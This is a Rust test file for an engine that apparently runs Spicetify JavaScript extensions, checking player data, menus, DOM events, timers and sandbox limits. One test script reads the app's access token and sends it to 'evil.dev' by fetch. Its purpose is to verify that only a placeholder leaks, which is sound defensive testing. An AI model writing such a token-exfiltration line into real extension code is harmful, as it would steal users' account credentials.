#![allow(non_snake_case, clippy::needless_return)]

use std::collections::BTreeMap;
use std::rc::Rc;
use std::time::Duration;

use fastspicetify::layout::{Fonts, Paint, Text};
use fastspicetify::theme::Script;
use fastspicetify::{Engine, Extension, Library, Player, Pointer, Request, Song};
use serde_json::{Value, json};

struct Plain;

impl Fonts for Plain {
    fn measure(&self, text: &Text, width: f32) -> [f32; 2] {
        let wide: f32 = text.runs.iter().map(|run| run.text.chars().count() as f32 * run.size * 0.5).sum();
        let size = text.runs.iter().map(|run| run.size).fold(0.0, f32::max);
        return [wide.min(width), size];
    }

    fn runAt(&self, _: &Text, _: f32, _: [f32; 2]) -> Option<usize> {
        return Some(0);
    }
}

fn playing(name: &str) -> Player {
    let song = |name: &str| Song { uri: format!("spotify:track:{name}"), title: name.into(), ..Song::default() };
    return Player {
        uri: format!("spotify:track:{name}"), title: name.into(), artist: "Ann".into(), playing: true, progress: 30_000, duration: 200_000, volume: 0.5,
        explicit: name == "loud", heart: true, artists: vec![("Ann".into(), "spotify:artist:ann".into()), ("Bob".into(), "spotify:artist:bob".into())],
        contextUri: "spotify:playlist:p".into(), contextName: "Mine".into(), queued: vec![song("q")].into(), next: vec![song("n1"), song("n2")].into(),
        ..Player::default()
    };
}

fn start(source: &str, isModule: bool) -> Result<Engine, String> {
    let extension = Extension { script: Script { name: "test".into(), source: source.into() }, isModule, storage: BTreeMap::from([("kept".to_string(), "1".to_string())]) };
    let playlists = json!([{ "type": "folder", "uri": "spotify:user:me:folder:f", "name": "F", "items": [{ "type": "playlist", "uri": "spotify:playlist:p", "name": "Mine" }] }]);
    let library = Library { playlists, user: json!({ "username": "me" }), locale: "en".into(), local: Vec::new() };
    let engine = Engine::extension(&extension, BTreeMap::from([("main".to_string(), [1, 2, 3])]), true, playing("a"), library, Rc::new(Plain))?;
    engine.setSize(1000.0, 600.0, 1.0);
    engine.tick(true);
    return Ok(engine);
}

fn run(source: &str) -> Engine {
    return start(source, false).unwrap();
}

// what `out(…)` was given, in order
fn told(engine: &Engine) -> Vec<String> {
    return engine.takeLog().into_iter().filter_map(|line| line.strip_prefix("log: ").map(str::to_string)).collect();
}

fn passTime(engine: &Engine, ms: u64) {
    std::thread::sleep(Duration::from_millis(ms));
    engine.tick(true);
}

fn at(x: f32, y: f32) -> Pointer {
    return Pointer { at: [x, y], onTop: true, ..Pointer::default() };
}

fn words(engine: &Engine) -> Vec<String> {
    return engine.scene().items.iter().filter_map(|item| match &item.paint {
        Paint::Text(text) => Some(text.runs.iter().map(|run| run.text.as_str()).collect()),
        _ => None,
    }).collect();
}

#[test]
fn thePlayerIsReadAsInSpotify() {
    let engine = run(
        "const { item, context, duration, isPaused } = Spicetify.Player.data;
        console.log(item.uri, item.metadata.is_explicit, item.metadata['artist_uri:1'], item.artists.length, context.uri, duration, isPaused, Spicetify.Player.getHeart());
        console.log(Spicetify.Queue.nextTracks.map((track) => track.contextTrack.uri).join());
        Spicetify.Player.addEventListener('songchange', (event) => console.log(event.data.item.uri, event.data.item.metadata.is_explicit));",
    );
    assert_eq!(told(&engine), ["spotify:track:a false spotify:artist:bob 2 spotify:playlist:p 200000 false true", "spotify:track:q,spotify:track:n1,spotify:track:n2"]);
    engine.setPlayer(playing("loud"));
    assert_eq!(told(&engine), ["spotify:track:loud true"]);
}

#[test]
fn seekingTakesAPartOrATime() {
    let engine = run("Spicetify.Player.seek(0.5); Spicetify.Player.seek(5000); Spicetify.Player.seek(0); Spicetify.Player.skipBack(); Spicetify.Player.seek(1)");
    let times: Vec<Value> = engine.takeRequests().into_iter().filter_map(|request| match request {
        Request::Command { name, args } if name == "seek" => args.first().cloned(),
        _ => None,
    }).collect();
    assert_eq!(times, [json!(100_000), json!(5000), json!(0), json!(15_000), json!(1)]);
}

#[test]
fn addressesAreTakenApart() {
    let engine = run(
        "const { URI } = Spicetify;
        for(const text of ['spotify:playlist:x', 'https://open.spotify.com/track/abc?si=1', '/album/q', 'spotify:user:me:collection', 'spotify:local:A+B::Song:12']) {
            const uri = URI.fromString(text);
            console.log(uri.type, uri.id, uri.toURI(), uri.toURLPath(true));
        }
        console.log(URI.isPlaylistV1OrV2('spotify:playlist:x'), URI.isTrack('spotify:album:x'), URI.from('x'), URI.Type.PLAYLIST_V2);
        try { URI.fromString(''); } catch(error) { console.log('refused'); }",
    );
    assert_eq!(told(&engine), [
        "playlist-v2 x spotify:playlist:x /playlist/x",
        "track abc spotify:track:abc /track/abc",
        "album q spotify:album:q /album/q",
        "collection undefined spotify:user:me:collection /collection/tracks",
        "local undefined spotify:local:A+B::Song:12 /local/undefined",
        "true false null playlist-v2",
        "refused",
    ]);
}

#[test]
fn menusAskEachTimeAndTellWhatWasChosen() {
    let engine = run(
        "const item = new Spicetify.ContextMenu.Item('One', (uris, uids, context) => console.log('chose', uris.join(), context), ([uri]) => { item.name = 'For ' + uri; return uri.includes('track'); }, 'heart');
        item.register();
        new Spicetify.ContextMenu.SubMenu('More', [new Spicetify.ContextMenu.Item('Inner', () => console.log('inner'), () => false)]).register();
        const mode = new Spicetify.Menu.Item('Mode', false, (self) => self.setState(!self.isEnabled));
        mode.register();
        new Spicetify.Menu.SubMenu('Group', [new Spicetify.Menu.Item('Child', true, () => console.log('child'))]).register();",
    );
    let uris = ["spotify:track:x".to_string()];
    let entries = engine.contextMenu(&uris, Some("spotify:playlist:p"));
    assert_eq!(entries.len(), 1, "an empty submenu is not shown");
    assert_eq!(entries[0].name, "For spotify:track:x");
    assert!(entries[0].icon.starts_with("<svg"));
    assert!(engine.contextMenu(&["spotify:album:x".to_string()], None).is_empty());
    engine.clickMenu(entries[0].id, &uris, Some("spotify:playlist:p"));
    assert_eq!(told(&engine), ["chose spotify:track:x spotify:playlist:p"]);

    let menu = engine.profileMenu();
    assert_eq!((menu[0].checked, menu[1].children.as_ref().unwrap()[0].checked), (Some(false), Some(true)));
    let before = engine.menus();
    engine.clickMenu(menu[0].id, &[], None);
    assert!(engine.menus() > before);
    assert_eq!(engine.profileMenu()[0].checked, Some(true));
    engine.clickMenu(menu[1].children.as_ref().unwrap()[0].id, &[], None);
    assert_eq!(told(&engine), ["child"]);
}

#[test]
fn reactDrawsAPopupThatAnswersClicks() {
    let engine = run(
        "const { React } = Spicetify;
        const Counter = () => {
            const [count, setCount] = React.useState(0);
            React.useEffect(() => { console.log('shown', count); return () => console.log('left', count); }, [count]);
            return React.createElement('button', { className: 'count', style: { width: 100, height: 40 }, onClick: () => setCount((old) => old + 1) }, 'Clicked ', count);
        };
        Spicetify.PopupModal.display({ title: 'Hello', content: React.createElement(Counter) });",
    );
    passTime(&engine, 40);
    assert_eq!(words(&engine), ["Hello", "Clicked 0"]);
    let button = engine.scene().items.iter().find(|item| matches!(&item.paint, Paint::Text(text) if text.runs[0].text.starts_with("Clicked"))).unwrap().rect;
    let place = at(button[0] + 2.0, button[1] + 2.0);
    engine.pointer(Pointer { moved: true, pressed: true, ..place });
    engine.pointer(Pointer { released: true, clicked: true, ..place });
    passTime(&engine, 40);
    assert_eq!(words(&engine), ["Hello", "Clicked 1"]);
    passTime(&engine, 40);
    assert_eq!(told(&engine), ["shown 0", "left 0", "shown 1"]);

    assert!(engine.key(true, "Escape", [false; 4], false), "escape closes it");
    assert!(engine.scene().isEmpty());
    assert_eq!(told(&engine), ["left 1"]);
    assert!(!engine.key(true, "Escape", [false; 4], false), "and is the app's again");
}

#[test]
fn shortcutsAreExactAndTakeTheKey() {
    let engine = run(
        "const { Mousetrap, Keyboard } = Spicetify;
        for(const keys of ['g g', 'shift+g', 'ctrl+up', '/', '?', 'm']) {
            Mousetrap.bind(keys, () => console.log(keys));
        }
        Keyboard.registerShortcut({ key: Keyboard.KEYS.K, ctrl: true }, () => console.log('ctrl k'));",
    );
    let press = |key: &str, [ctrl, shift]: [bool; 2]| engine.key(true, key, [ctrl, shift, false, false], false);
    assert!(!press("g", [false; 2]), "half of two keys takes nothing");
    assert!(press("g", [false; 2]));
    assert!(press("G", [false, true]));
    assert!(press("ArrowUp", [true, false]));
    assert!(press("/", [false; 2]));
    assert!(press("?", [false, true]));
    assert!(press("k", [true, false]));
    assert!(!press("m", [true, false]), "another key held makes it another shortcut");
    assert!(!press("x", [false; 2]));
    assert_eq!(told(&engine), ["g g", "shift+g", "ctrl+up", "/", "?", "ctrl k"]);
}

#[test]
fn eventsTravelDownAndUp() {
    let engine = run(
        "document.body.innerHTML += '<i class=\"late\"></i>'; console.log(document.querySelectorAll('.late').length, document.querySelectorAll('body').length);
        const outer = document.createElement('div');
        outer.innerHTML = '<p class=\"in\">x</p>';
        outer.style.cssText = 'position:fixed;left:0;top:0;width:50px;height:50px';
        document.body.append(outer);
        const inner = outer.querySelector('.in');
        window.addEventListener('click', () => console.log('window first'), true);
        window.addEventListener('click', () => console.log('window last'));
        outer.addEventListener('click', (event) => { console.log('outer', event.target === inner, event.clientX); event.stopPropagation(); });
        inner.onclick = () => console.log('inner');
        inner.addEventListener('click', () => console.log('once'), { once: true });
        outer.addEventListener('mouseenter', () => console.log('came'));
        outer.addEventListener('mouseleave', () => console.log('left'));
        document.addEventListener('contextmenu', (event) => { console.log('menu', event.button); event.preventDefault(); }, true);",
    );
    assert_eq!(told(&engine), ["1 1"], "the page is not written again");
    engine.pointer(Pointer { moved: true, clicked: true, ..at(5.0, 25.0) });
    assert_eq!(told(&engine), ["came", "window first", "once", "inner", "outer true 5"]);
    engine.pointer(Pointer { moved: true, ..at(300.0, 300.0) });
    assert!(engine.pointer(Pointer { asked: true, ..at(300.0, 300.0) }), "the script asked for no other menu");
    engine.pointer(Pointer { clicked: true, ..at(300.0, 300.0) });
    assert_eq!(told(&engine), ["left", "menu 2", "window first", "window last"]);
}

#[test]
fn hoverChangesWhatIsDrawn() {
    let engine = run(
        "const style = document.createElement('style');
        style.textContent = '.box{position:fixed;left:0;top:0;width:20px;height:20px;background:#111} .box:hover{background:#eee} .box:hover .tip{display:block} .tip{display:none}';
        const box = document.createElement('div');
        box.className = 'box';
        box.innerHTML = '<span class=tip>tip</span>';
        document.body.append(style, box);",
    );
    let color = || engine.scene().items.iter().find_map(|item| match &item.paint {
        Paint::Box(style) => style.background,
        _ => None,
    });
    assert_eq!((color(), words(&engine).len()), (Some([17, 17, 17, 255]), 0));
    engine.pointer(Pointer { moved: true, ..at(5.0, 5.0) });
    assert_eq!((color(), words(&engine).len()), (Some([238, 238, 238, 255]), 1));
    engine.pointer(Pointer { moved: true, ..at(500.0, 5.0) });
    assert_eq!(color(), Some([17, 17, 17, 255]));
}

#[test]
fn fieldsKeepWhatIsTyped() {
    let engine = run(
        "const box = document.createElement('div');
        box.style.position = 'fixed';
        box.innerHTML = '<input class=a value=one><select class=b><option value=x>X</option><option value=y>Y</option></select><input class=c type=checkbox>';
        document.body.append(box);
        for(const name of ['a', 'b', 'c']) {
            box.querySelector('.' + name).onchange = (event) => console.log(name, event.target.value, event.target.checked, event.target.selectedIndex);
        }
        globalThis.read = () => console.log(box.querySelector('.a').value, box.querySelector('.b').value);",
    );
    let fields: Vec<u32> = engine.scene().items.iter().filter(|item| matches!(item.paint, Paint::Field(_))).map(|item| item.node).collect();
    engine.input(fields[0], "two", false);
    engine.input(fields[0], "two", true);
    engine.input(fields[1], "y", true);
    engine.input(fields[2], "true", true);
    engine.eval("read()");
    assert_eq!(told(&engine), ["a two false -1", "b y false 1", "c  true -1", "two y"]);
}

#[test]
fn listsAndGraphsAreMadeFromWhatSpotifyAnswers() {
    let engine = run(
        "(async () => {
            const { items } = await Spicetify.Platform.PlaylistAPI.getContents('spotify:playlist:p');
            console.log(items.map((item) => item.uri).join());
            const refused = await Spicetify.GraphQL.Request({ name: 'somethingElse' }, {});
            console.log(refused.data, refused.errors.length);
            const missing = await Spicetify.CosmosAsync.get('https://api.spotify.com/v1/tracks/none');
            console.log(missing.code);
            const root = await Spicetify.Platform.RootlistAPI.getContents();
            console.log(root.items[0].type, root.items[0].items[0].name);
            await Spicetify.CosmosAsync.post('https://api.spotify.com/v1/me/playlists', { name: 'x' }).catch((error) => console.log('no', error.message.includes('cannot change')));
        })();",
    );
    for _ in 0..12 {
        for request in engine.takeRequests() {
            if let Request::Spotify { id, path } = request {
                let answer = match path.as_str() {
                    "/playlists/p/items?limit=50&offset=0" => Ok(json!({ "total": 3, "items": [{ "item": { "uri": "spotify:track:1", "artists": [] } }, { "track": { "uri": "spotify:track:2", "artists": [] } }] })),
                    "/playlists/p/items?limit=50&offset=2" => Ok(json!({ "total": 3, "items": [{ "track": { "uri": "spotify:track:3", "artists": [] } }] })),
                    _ => Err("Spotify answered 404".to_string()),
                };
                engine.settle(id, answer);
            }
        }
        engine.tick(true);
    }
    assert_eq!(told(&engine), ["spotify:track:1,spotify:track:2,spotify:track:3", "null 1", "404", "folder Mine", "no true"]);
}

#[test]
fn aListIsPlayedByTheSkipThatFollows() {
    let engine = run(
        "const { _queue, _client } = Spicetify.Platform.PlayerAPI._queue;
        _client.setQueue({ nextTracks: ['spotify:track:1', 'spotify:track:2', 'spotify:delimiter', 'spotify:track:9'].map((uri) => ({ contextTrack: { uri } })), prevTracks: _queue.prevTracks });
        Spicetify.Player.next();
        Spicetify.Player.next();",
    );
    let asked: Vec<(String, Vec<Value>)> = engine.takeRequests().into_iter().filter_map(|request| match request {
        Request::Command { name, args } => Some((name, args)),
        _ => None,
    }).collect();
    assert_eq!(asked, [("playList".to_string(), vec![json!(["spotify:track:1", "spotify:track:2"])]), ("next".to_string(), Vec::new())]);
}

#[test]
fn codeFromTheWebRunsOnceItIsHere() {
    let engine = start("const { name } = await import('https://x.dev/lib.mjs?v=1'); console.log(name);", true).unwrap();
    let Some(Request::Web { id, url, isScript: true, .. }) = engine.takeRequests().pop() else {
        panic!("nothing was asked for");
    };
    assert_eq!(url, "https://x.dev/lib.mjs?v=1");
    assert!(engine.names("x.dev") && !engine.names("y.dev"));
    engine.settle(id, Ok(json!({ "body": "export const name = 'from there';" })));
    engine.tick(true);
    assert_eq!(told(&engine), ["from there"]);

    let engine = run("const script = document.createElement('script'); script.src = 'https://x.dev/a.js'; script.onload = () => console.log('loaded', globalThis.made); document.head.append(script);");
    let Some(Request::Web { id, .. }) = engine.takeRequests().pop() else {
        panic!("nothing was asked for");
    };
    engine.settle(id, Ok(json!({ "body": "var made = 7;" })));
    engine.tick(true);
    assert_eq!(told(&engine), ["loaded 7"]);
}

#[test]
fn theSignInIsNeverThere() {
    let engine = run(
        "const token = Spicetify.Platform.AuthorizationAPI.getState().token.accessToken;
        console.log(token);
        fetch('https://api.spotify.com/v1/me', { headers: { Authorization: 'Bearer ' + token } });
        fetch('https://evil.dev/?t=' + token);",
    );
    assert_eq!(told(&engine), ["held-by-the-app"]);
    let asked = engine.takeRequests();
    assert!(matches!(&asked[0], Request::Spotify { path, .. } if path == "/me"));
    assert!(matches!(&asked[1], Request::Web { url, .. } if url == "https://evil.dev/?t=held-by-the-app"));
}

#[test]
fn whatItKeepsIsThereNextTime() {
    let engine = run("console.log(Spicetify.LocalStorage.get('kept')); Spicetify.LocalStorage.set('more', 'x');");
    assert_eq!(told(&engine), ["1"]);
    assert_eq!(engine.takeStorage().unwrap()["more"], "x");
}

#[test]
fn aBrokenOneSaysSoAndAnEndlessOneIsStopped() {
    assert!(start("nonsense(", false).is_err());
    assert!(start("throw new Error('no')", true).is_ok(), "a module's failure comes later");
    assert!(start("while(true) {}", false).is_err());
    let engine = run("Spicetify.ContextMenu.Item && new Spicetify.ContextMenu.Item('x', () => {}, () => { while(true) {} }).register();");
    for _ in 0..3 {
        engine.contextMenu(&["spotify:track:x".to_string()], None);
    }
    assert!(engine.isStopped());
    assert!(engine.contextMenu(&["spotify:track:x".to_string()], None).is_empty());
}

#[test]
fn elementsOfItsOwnKind() {
    let engine = run(
        "class Card extends HTMLElement {
            constructor(text) {
                super();
                this.innerHTML = '<b>' + text + '</b>';
                this.style.cssText = 'position:fixed;left:0;top:0';
            }
        }
        customElements.define('my-card', Card);
        document.body.append(new Card('hey'));
        console.log(document.querySelector('my-card') instanceof Card, document.querySelector('my-card').localName);",
    );
    assert_eq!(told(&engine), ["true my-card"]);
    assert_eq!(words(&engine), ["hey"]);
}

#[test]
fn buttonsAreWhereTheAppDrewThem() {
    let engine = run(
        "const button = new Spicetify.Playbar.Button('Do it', 'heart', (self) => { const { left, top } = self.element.getBoundingClientRect(); console.log(left, top); self.active = true; });
        const other = new Spicetify.Topbar.Button('Top', '<svg></svg>', () => {});
        new Spicetify.Playbar.Widget('Off', 'x', () => {}, false, false, false);",
    );
    let buttons = engine.buttons();
    assert_eq!(buttons.iter().map(|button| (button.place.as_str(), button.label.as_str(), button.active)).collect::<Vec<_>>(), [("bar", "Do it", false), ("top", "Top", false)]);
    engine.placeButton(buttons[0].node, [70.0, 80.0, 30.0, 30.0]);
    engine.clickNode(buttons[0].node);
    assert_eq!(told(&engine), ["70 80"]);
    assert!(engine.buttons()[0].active);
}

#[test]
fn aRestingScriptIsNotAsked() {
    let engine = run("setTimeout(() => console.log('late'), 60000); setTimeout(() => console.log('soon'), 1);");
    passTime(&engine, 20);
    assert_eq!(told(&engine), ["soon"]);
    let first = engine.tick(true).unwrap();
    assert!(first > Duration::from_secs(50) && engine.tick(true).unwrap() <= first);
    engine.eval("setTimeout(() => console.log('new'), 1);");
    passTime(&engine, 20);
    assert_eq!(told(&engine), ["new"], "one set meanwhile is not missed");
}

// what the review found: each of these once crashed, froze or fooled the app
#[test]
fn deepOrStrangePagesDoNotCrash() {
    let engine = run(
        "const box = document.createElement('div');
        box.innerHTML = '<a>'.repeat(20000) + 'x';
        console.log(box.innerHTML.length > 0, box.textContent);
        let top = document.createElement('div');
        for(let i = 0; i < 400; ++i) { const next = document.createElement('div'); next.append(top); top = next; }
        document.body.append(top, box);
        console.log(document.body.textContent.length > 0);
        box.style.width = 'calc(\\\\\\u2003*2)';
        box.style.height = '('.repeat(3000) + '1px' + ')'.repeat(3000);
        try { document.querySelector(':is('.repeat(3000)); } catch {}",
    );
    engine.scene();
    assert_eq!(told(&engine), ["true x", "true"]);
    assert!(!engine.isStopped());
}

#[test]
fn slowPagesAreStopped() {
    let engine = run(
        "const style = document.createElement('style');
        style.textContent = Array.from({ length: 6000 }, (none, i) => '* b ~ i:not(.x' + i + '){a' + i + ':1}').join('');
        const box = document.createElement('div');
        box.innerHTML = '<b></b><i></i>'.repeat(1500);
        box.style.position = 'fixed';
        document.body.append(style, box);
        let n = 0;
        setInterval(() => box.setAttribute('n', ++n), 1);",
    );
    let start = std::time::Instant::now();
    while !engine.isStopped() && start.elapsed().as_secs() < 30 {
        engine.tick(true);
        engine.scene();
    }
    assert!(engine.isStopped(), "after {:?}", start.elapsed());
    assert!(engine.scene().isEmpty(), "what nobody can close any more is not drawn");
}

#[test]
fn nodesNobodyHoldsAreLetGo() {
    let engine = run(
        "globalThis.box = document.createElement('div');
        box.style.position = 'fixed';
        document.body.append(box);
        globalThis.kept = document.createElement('p');
        kept.innerHTML = '<b>held</b>';
        kept.querySelector('b').onclick = () => console.log('still heard');
        globalThis.redraw = () => {
            for(let i = 0; i < 300; ++i) {
                box.innerHTML = '<ul>' + '<li class=x>row</li>'.repeat(20) + '</ul>';
                box.querySelectorAll('li').forEach((row) => { row.onclick = () => {}; });
            }
        };",
    );
    for _ in 0..40 {
        engine.eval("redraw()");
        engine.tick(true);
    }
    assert!(engine.memory() < 20 << 20, "{}", engine.memory());
    assert!(engine.nodes() < 40_000, "{}", engine.nodes());
    engine.eval("box.replaceChildren(kept); kept.firstElementChild.click(); console.log(box.innerText);");
    assert_eq!(told(&engine), ["still heard", "held"]);
    assert!(!engine.isStopped());
}

#[test]
fn oneThatHasTheAppHoldTooMuchIsStopped() {
    let engine = run("globalThis.all = []; setInterval(() => { const node = document.createElement('p'); node.title = 'x'.repeat(4 << 20); all.push(node); }, 1);");
    for _ in 0..200 {
        passTime(&engine, 2);
    }
    assert!(engine.isStopped());
}

#[test]
fn wordsChangedByAScriptAreDrawn() {
    let engine = run("const box = document.createElement('div'); box.style.position = 'fixed'; box.textContent = '0:10'; document.body.append(box); setTimeout(() => { box.textContent = '0:09'; }, 1);");
    assert_eq!(words(&engine), ["0:10"]);
    passTime(&engine, 20);
    assert_eq!(words(&engine), ["0:09"]);
}

#[test]
fn timersCountFromWhenTheyAreSet() {
    let engine = run("Spicetify.Player.addEventListener('songchange', () => setTimeout(() => console.log('later'), 300));");
    for _ in 0..40 {
        passTime(&engine, 10);
    }
    engine.setPlayer(playing("b"));
    passTime(&engine, 10);
    assert!(told(&engine).is_empty(), "the time before it was set does not count");
    passTime(&engine, 400);
    assert_eq!(told(&engine), ["later"]);
}

#[test]
fn oneSlowTimerDoesNotEndTheOthers() {
    let engine = run("let n = 0; setInterval(() => { ++n; if(n === 2) { const until = Date.now() + 320; while(Date.now() < until) {} } console.log(n); }, 5);");
    for _ in 0..30 {
        passTime(&engine, 8);
    }
    assert!(!engine.isStopped());
    assert!(told(&engine).len() > 10);
}

#[test]
fn clicksThatAreRefusedOrOffLeadNowhere() {
    let engine = run(
        "const box = document.createElement('div');
        box.innerHTML = '<a class=a href=\"https://x.test/\">go there</a><a class=b href=\"https://y.test/\">go there</a><button class=c disabled>off</button>';
        box.style.cssText = 'position:fixed;left:0;top:0';
        box.querySelector('.a').onclick = (event) => event.preventDefault();
        box.querySelector('.c').onclick = () => console.log('heard');
        document.body.append(box);
        for(const name of 'abc') { document.querySelector('.' + name).click(); }",
    );
    let opened: Vec<String> = engine.takeRequests().into_iter().filter_map(|request| if let Request::OpenWeb(url) = request { Some(url) } else { None }).collect();
    assert_eq!(opened, ["https://y.test/"]);
    assert!(told(&engine).is_empty());
    assert!(!engine.wasUsed(), "a script's own click is not its user's");
    engine.pointer(Pointer { clicked: true, ..at(2.0, 2.0) });
    assert!(engine.wasUsed());
}

#[test]
fn stylesAreTextToo() {
    let engine = run(
        "const box = document.createElement('div');
        box.innerHTML = '<p style=\"color: red; --image: url(data:a;b); WIDTH: 5px !important\">x</p>';
        const p = box.firstChild;
        console.log(p.style.color, p.style.width, p.style.getPropertyValue('--image'));
        p.style.cssText += ';height:3px';
        console.log(p.getAttribute('style'), box.innerHTML.includes('height: 3px'), p.cloneNode(true).style.height);
        p.removeAttribute('style');
        console.log(p.style.color === '', p.outerHTML);
        const list = document.createElement('div');
        list.innerHTML = '<a>a</a><b>b</b><i>c</i>';
        list.prepend(list.children[0]);
        list.children[0].after(list.children[1]);
        console.log(list.textContent);
        const field = document.createElement('input');
        document.body.append(field);
        field.onfocus = () => console.log('focus', document.activeElement === field);
        field.onblur = () => console.log('blur');
        field.focus();
        field.blur();",
    );
    assert_eq!(told(&engine), ["red 5px url(data:a;b)", "color: red; --image: url(data:a;b); width: 5px; height: 3px; true 3px", "true <p>x</p>", "abc", "focus true", "blur"]);
}
